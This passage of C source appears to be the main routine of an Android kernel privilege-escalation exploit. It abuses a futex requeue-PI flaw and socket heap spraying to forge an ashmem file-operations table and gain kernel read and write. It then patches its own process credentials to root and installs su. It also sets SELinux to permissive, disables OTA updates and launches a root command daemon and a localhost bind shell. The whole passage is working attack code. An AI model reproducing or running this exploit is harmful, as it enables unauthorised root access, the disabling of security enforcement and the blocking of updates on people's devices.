            ASHMEM_MISC_FOPS, ASHMEM_FOPS);

    lower_oom_score();

    if (!prepare_stack_stamp()) {
        dprintf(2, "[-] failed to prepare stack stamper errno=%d\n", errno);
        return 2;
    }

    if (g_selinux_only && !leak_test && !getenv("GL_FORCE_HEAP")) {
        dprintf(2, "[heap] skipping heap spray (selinux-only uses init_task lock)\n");
    } else {
        if (!prepare_reclaimed_page()) {
            dprintf(2, "[-] failed to prepare writable kernel page\n");
            if (leak_test)
                return 2;
            retry_or_hold();
        }
    }
    make_reclaimed_write_payload();
    if (g_selinux_only)
        dprintf(2, "[phase1] value=%08x → selinux_state=%08x (enforcing byte1=0x%02x)\n",
                g_profile.selinux_safe_parent | 1u, g_profile.selinux_enforcing,
                (unsigned)((g_profile.selinux_safe_parent | 1u) >> 8) & 0xFFu);
    if (leak_test) {
        dprintf(2, "[leak-test] fake_lock=%08x fake_fops=%08x\n", g_fake_lock, g_fake_fops);
        int hit = find_reclaim_value(0x200 + g_profile.fops_open_off, g_profile.ashmem_open);
        if (hit >= 0) {
            dprintf(2, "[leak-test] RECLAIM OK: payload in socket %d\n", hit);
        } else {
            dprintf(2, "[leak-test] RECLAIM FAILED: payload not in any socket\n");
        }
        unsigned payload_count = 0;
        uint8_t *peek = malloc(MM_SLAB_SIZE);
        if (peek) {
            for (unsigned i = 0; i < g_reclaim_made; i++) {
                ssize_t n = recv(g_reclaim_svs[i][1], peek, RECLAIM_DATA, MSG_PEEK | MSG_DONTWAIT);
                if (n == RECLAIM_DATA &&
                    *(uint32_t *)(peek + 0x200 + g_profile.fops_open_off) == g_profile.ashmem_open)
                    payload_count++;
            }
            free(peek);
        }
        dprintf(2, "[leak-test] %u/%u sockets contain our payload\n", payload_count, g_reclaim_made);
        return hit >= 0 ? 0 : 2;
    }

    /* Pre-verify reclaim page (full exploit only) */
    if (!g_selinux_only && g_reclaim_svs) {
        int hit = find_reclaim_value(0x200 + g_profile.fops_open_off, g_profile.ashmem_open);
        if (hit >= 0) {
            dprintf(2, "[DIAG] reclaim page data OK: payload in socket %d\n", hit);
        } else {
            dprintf(2, "[DIAG] WARNING: reclaim payload not found in any socket!\n");
        }
        fsync(2);
    }

    pthread_t w, o, c;
    pthread_create(&w, NULL, waiter_fn, NULL);
    pthread_create(&o, NULL, owner_fn, NULL);
    pthread_create(&c, NULL, consumer_fn, NULL);
    while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
        usleep(1000);
    usleep(200000);
    dprintf(2, "[m] CMP_REQUEUE_PI\n");
    errno = 0;
    syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
    dprintf(2, "[m] returned errno=%d (want 35)\n", errno);
    fsync(2);

    if (g_selinux_only) {
        dprintf(2, "[phase1] waiting for consumer (may oops)...\n");
        fsync(2);
        for (int i = 0; i < 100; i++) {
            if (atomic_load(&consumer_done))
                break;
            usleep(100000);
        }
        usleep(500000);
        dprintf(2, "[phase1] checking selinux...\n");
        fsync(2);
        if (selinux_is_permissive()) {
            dprintf(2, "[phase1] SELinux is now PERMISSIVE! Run phase 2.\n");
            return 0;
        } else {
            dprintf(2, "[-] SELinux still enforcing after phase1\n");
            return 6;
        }
    }

    dprintf(2, "[dbg] waiting for consumer_done, checking reclaim...\n");
    fsync(2);
    int hit = -1;
    while (!atomic_load(&consumer_done)) {
        hit = find_fake_fops_word(GL_FOPS_ERASE_MARKER_OFF, TARGET_MISC_FOPS);
        if (hit >= 0)
            break;
        usleep(1000);
    }
    while (!atomic_load(&consumer_done))
        usleep(1000);
    if (hit < 0)
        hit = find_fake_fops_word(GL_FOPS_ERASE_MARKER_OFF, TARGET_MISC_FOPS);
    dprintf(2, "[write] reclaim socket=%d\n", hit);
    if (hit < 0) {
        dprintf(2, "[-] fops marker absent from every reclaim socket; holding reclaim\n");
        fsync(2);
        for (;;)
            sleep(3600);
    }
    dprintf(2, "[write] fops stage returned; opening %s\n", TARGET_DEVICE);
    int afd = open(TARGET_DEVICE, O_RDWR | O_CLOEXEC);
    if (afd < 0) {
        dprintf(2, "[-] ashmem open failed errno=%d\n", errno);
        return 5;
    }
    dprintf(2, "[dbg] opened %s fd=%d\n", TARGET_DEVICE, afd);
    fsync(2);
    uint32_t check = 0;
    if (!kernel_read_u32(afd, g_fake_fops + g_profile.fops_read_off, &check) ||
        check != CONFIGFS_READ_FILE) {
        dprintf(2, "[-] preloaded read slot failed value=%08x errno=%d\n", check, errno);
        fsync(2);
        retry_or_hold();
    }
    dprintf(2, "[krw] arbitrary read + zero-write active; read=%08x\n", check);
    fsync(2);

    if (!validate_runtime_profile(afd)) {
        dprintf(2, "[-] loaded profile failed runtime validation; holding reclaim\n");
        fsync(2);
        retry_or_hold();
    }

    if (!prepare_root_listener()) {
        dprintf(2, "[-] command listener unavailable; holding reclaim\n");
        retry_or_hold();
    }

    uint32_t current_task = find_current_task(afd);
    if (!current_task) {
        dprintf(2, "[-] current task tail lookup failed; holding reclaim\n");
        fsync(2);
        retry_or_hold();
    }
    if (!patch_current_credentials(afd, current_task)) {
        dprintf(2, "[-] credential patch failed for task=%08x\n", current_task);
        retry_or_hold();
    }
    dprintf(2, "[root] uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());
    if (getuid() != 0 || geteuid() != 0)
        return 3;

    install_su(afd);

    pid_t daemon = fork();
    if (daemon < 0) {
        perror("fork daemon");
        return 4;
    }
    if (daemon == 0) {
        setsid();
        for (unsigned i = 0; i < g_reclaim_made; i++) {
            close(g_reclaim_svs[i][0]);
            close(g_reclaim_svs[i][1]);
        }
        close(afd);
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
            if (dn > 2)
                close(dn);
        }
        root_server();
        _exit(0);
    }
    dprintf(2, "[ROOT] uid=0 daemon pid=%d socket=@%s\n", daemon, ROOT_SOCK_NAME);

    if (g_profile.target_misc_fops && g_profile.target_original_fops) {
        uint32_t orig = g_profile.target_original_fops;
        kernel_write_data(afd, g_profile.target_misc_fops, &orig, sizeof(orig));
        dprintf(2, "[cleanup] restored target fops at %08x to %08x\n",
                g_profile.target_misc_fops, orig);
    }

    dprintf(2, "[diag] BEFORE selinux/mount — display procs:\n");
    fsync(2);
    system("ps -A 2>/dev/null | grep -E 'surfaceflinger|composer|sitatv|mmdisp|zygote' >&2");
    fsync(2);

    pid_t pc = fork();
    if (pc == 0) {
        if (g_profile.selinux_enforcing) {
            dprintf(2, "[diag] setting SELinux permissive...\n");
            fsync(2);
            kernel_set_permissive(afd, current_task);
            dprintf(2, "[diag] AFTER selinux permissive — display procs:\n");
            fsync(2);
            system("ps -A 2>/dev/null | grep -E 'surfaceflinger|composer|sitatv|mmdisp' >&2");
            fsync(2);
        }
        dprintf(2, "[diag] mounting su...\n");
        fsync(2);
        mount_su_all();
        dprintf(2, "[diag] AFTER mount_su — display procs:\n");
        fsync(2);
        system("ps -A 2>/dev/null | grep -E 'surfaceflinger|composer|sitatv|mmdisp' >&2");
        fsync(2);
        disable_ota();
        if (g_exec_script)
            run_root_script(g_exec_script);
        _exit(0);
    }
    if (pc > 0)
        waitpid(pc, NULL, 0);

    pid_t bs = fork();
    if (bs == 0) {
        setsid();
        for (unsigned i = 0; i < g_reclaim_made; i++) {
            close(g_reclaim_svs[i][0]);
            close(g_reclaim_svs[i][1]);
        }
        close(afd);
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
            if (dn > 2)
                close(dn);
        }
        bind_shell_server();
        _exit(0);
    }
    (void)bs;
    dprintf(2, "[bind] shell pid=%d: netcat 127.0.0.1:%d, launcher-manager 127.0.0.1:%d\n", bs,
            BIND_SHELL_PORT, LM_SHELL_PORT);

    dprintf(2, "[cleanup] freeing %u reclaim sockets\n", g_reclaim_made);
    for (unsigned i = 0; i < g_reclaim_made; i++) {
        close(g_reclaim_svs[i][0]);
        close(g_reclaim_svs[i][1]);
    }
    close(afd);
    dprintf(2, "[diag] FINAL — display procs:\n");
    fsync(2);
    system("ps -A 2>/dev/null | grep -E 'surfaceflinger|composer|sitatv|mmdisp' >&2");
    dprintf(2, "[diag] dmesg tail:\n");
    fsync(2);
    system("dmesg | tail -30 >&2");
    fsync(2);

    for (;;)
        sleep(3600);
}
